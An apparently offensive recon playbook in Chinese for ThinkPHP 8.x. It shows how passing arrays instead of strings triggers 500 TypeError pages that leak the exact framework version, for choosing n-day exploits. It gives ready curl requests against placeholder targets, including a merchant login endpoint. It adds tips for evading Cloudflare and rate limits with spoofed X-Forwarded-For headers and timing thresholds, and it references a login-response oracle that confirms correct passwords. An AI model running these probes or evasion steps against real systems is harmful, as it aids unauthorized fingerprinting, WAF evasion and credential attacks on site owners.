# ThinkPHP 8.x 数组参数类型混淆 → 500 类型错误页泄露精确版本

## 1. 原理与适用面

PHP 8 下，把字符串函数的入参从 string 换成 array 会抛 `TypeError`：

- `md5()` / `sha1()` 等：`Argument #1 ($string) must be of type string, array given`
- `strpos()` / `explode()` / `trim()` / `preg_match()` 等：`variable type error：array`

ThinkPHP 8 的全局异常处理器把它渲染成 500 异常页；生产模式下虽然隐藏了 File/trace/请求参数，
**页脚仍输出框架版本号**。

适用：ThinkPHP 8.x（同思路可试 5.x/6.x，报错文案会不同）+ 存在未登录可达的接口，
且后端对参数无类型校验。form 编码（`name[]=x`）与 JSON body（`"name": []`）都能触发。

价值：只泄露版本 → 用于选 n-day，本身不构成入侵；副产品是可以证明「该字段被服务端直接消费」
（例如 `safecode` 进入 `md5()`，说明它参与校验而不是被忽略）。

## 2. 请求（零凭据）

```bash
# 接口 A（form 编码）
curl -s --noproxy '*' -D - -X POST --data 'alias[]=forbid-sale' \
  "https://<TARGET>/index/Api/articleDetail"

# 接口 B（form 编码）
curl -s --noproxy '*' -D - -X POST --data 'token[]=1&category_key=' \
  "https://<TARGET>/shopApi/Shop/info"

# 接口 C（JSON body：商户端登录，口令层已通过时才会走到二级密码/校验分支）
curl -s --noproxy '*' -D - -X POST \
  -H 'Content-Type: application/json' \
  -d '{"username":"<REDACTED_USER>","password":"<REDACTED_PASS>","safecode":[]}' \
  "https://<MERCHANT_HOST>/merchantApi/user/login"
```

典型响应：

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8

<title>系统发生错误</title>
<h1>variable type error：array</h1>
...
<a href="http://www.thinkphp.cn">ThinkPHP</a> <span>V8.0.3</span>
```

JSON 接口的典型响应（实测 6839B）：

```
HTTP/1.1 500 Internal Server Error

<h1>md5(): Argument #1 ($string) must be of type string, array given</h1>
...
<a href="http://www.thinkphp.cn">ThinkPHP</a> <span>V8.0.3</span>
```

## 3. 判据

- 500 + body 含 `variable type error`（`array`）或 `md5(): Argument #1 ... array given`，页脚 `ThinkPHP Vx.y.z`；
- **必须有标量对照**：同一接口同一参数传标量（`alias=forbid-sale`、`"safecode":"0000"`）返回 200 业务回显，
  证明 500 由数组类型触发而非路由/后端本身故障。
- JSON 登录接口的标量对照还能顺带读出服务端分支：`safecode` 传字符串恒 200 + 业务 JSON
  （如 `{"code":0,"msg":"二级密码不正确"}`），说明口令层已通过、只剩第二因子门禁；
  这属于弱口令/认证面情报，别把 200 误判成漏洞。

## 4. 踩坑与边界

- 生产模式异常页通常**不回显** `File:` / trace / 请求参数，所以这条只能拿版本，别指望绝对路径。
- 由此判否：CVE-2024-34467（ThinkPHP `think_exception.tpl` XSS）依赖异常页渲染请求参数/路径，
  在本类生产模式下**不成立**，不要浪费时间试 XSS 载荷。
- 走代理会被 CDN 挡成 challenge 页（假 500/403）：`--noproxy '*'`、真实浏览器 UA、单线程 ≥1–2s。
- 有 Cloudflare/风控的目标：逐发随机 `X-Forwarded-For`、间隔 ≥2.2s（实测阈值），
  否则 1015/挑战页会污染结论。
- 参数名不用字典猜：拿接口正常业务调用的参数名（alias、token、category_key、id、safecode…）加 `[]` 即可；
  批量做法是把已枚举到的全部参数逐个 `name[]=x` 打一遍。JSON 接口把字符串字段改成 `[]` / `{}`。

## 5. 与同类条目的关系

- TP 3.1.3 用「模板不存在异常页」取版本 + 绝对路径（g=/m=/a= 路由），机制不同，见
  `thinkphp-精确版本与绝对路径识别-异常页法`。
- 本条是 TP 8.x 的**输入类型混淆**触发路径，不依赖不存在的模板/控制器，也不依赖 debug 开关。
- 同一商户登录接口的登录响应三态 oracle（70B「二级密码不正确」= 口令正确）见
  `jingmallpro-merchant-login-safecode-3state-oracle`；本条只负责「数组参数 → 500 → 版本/字段消费证据」。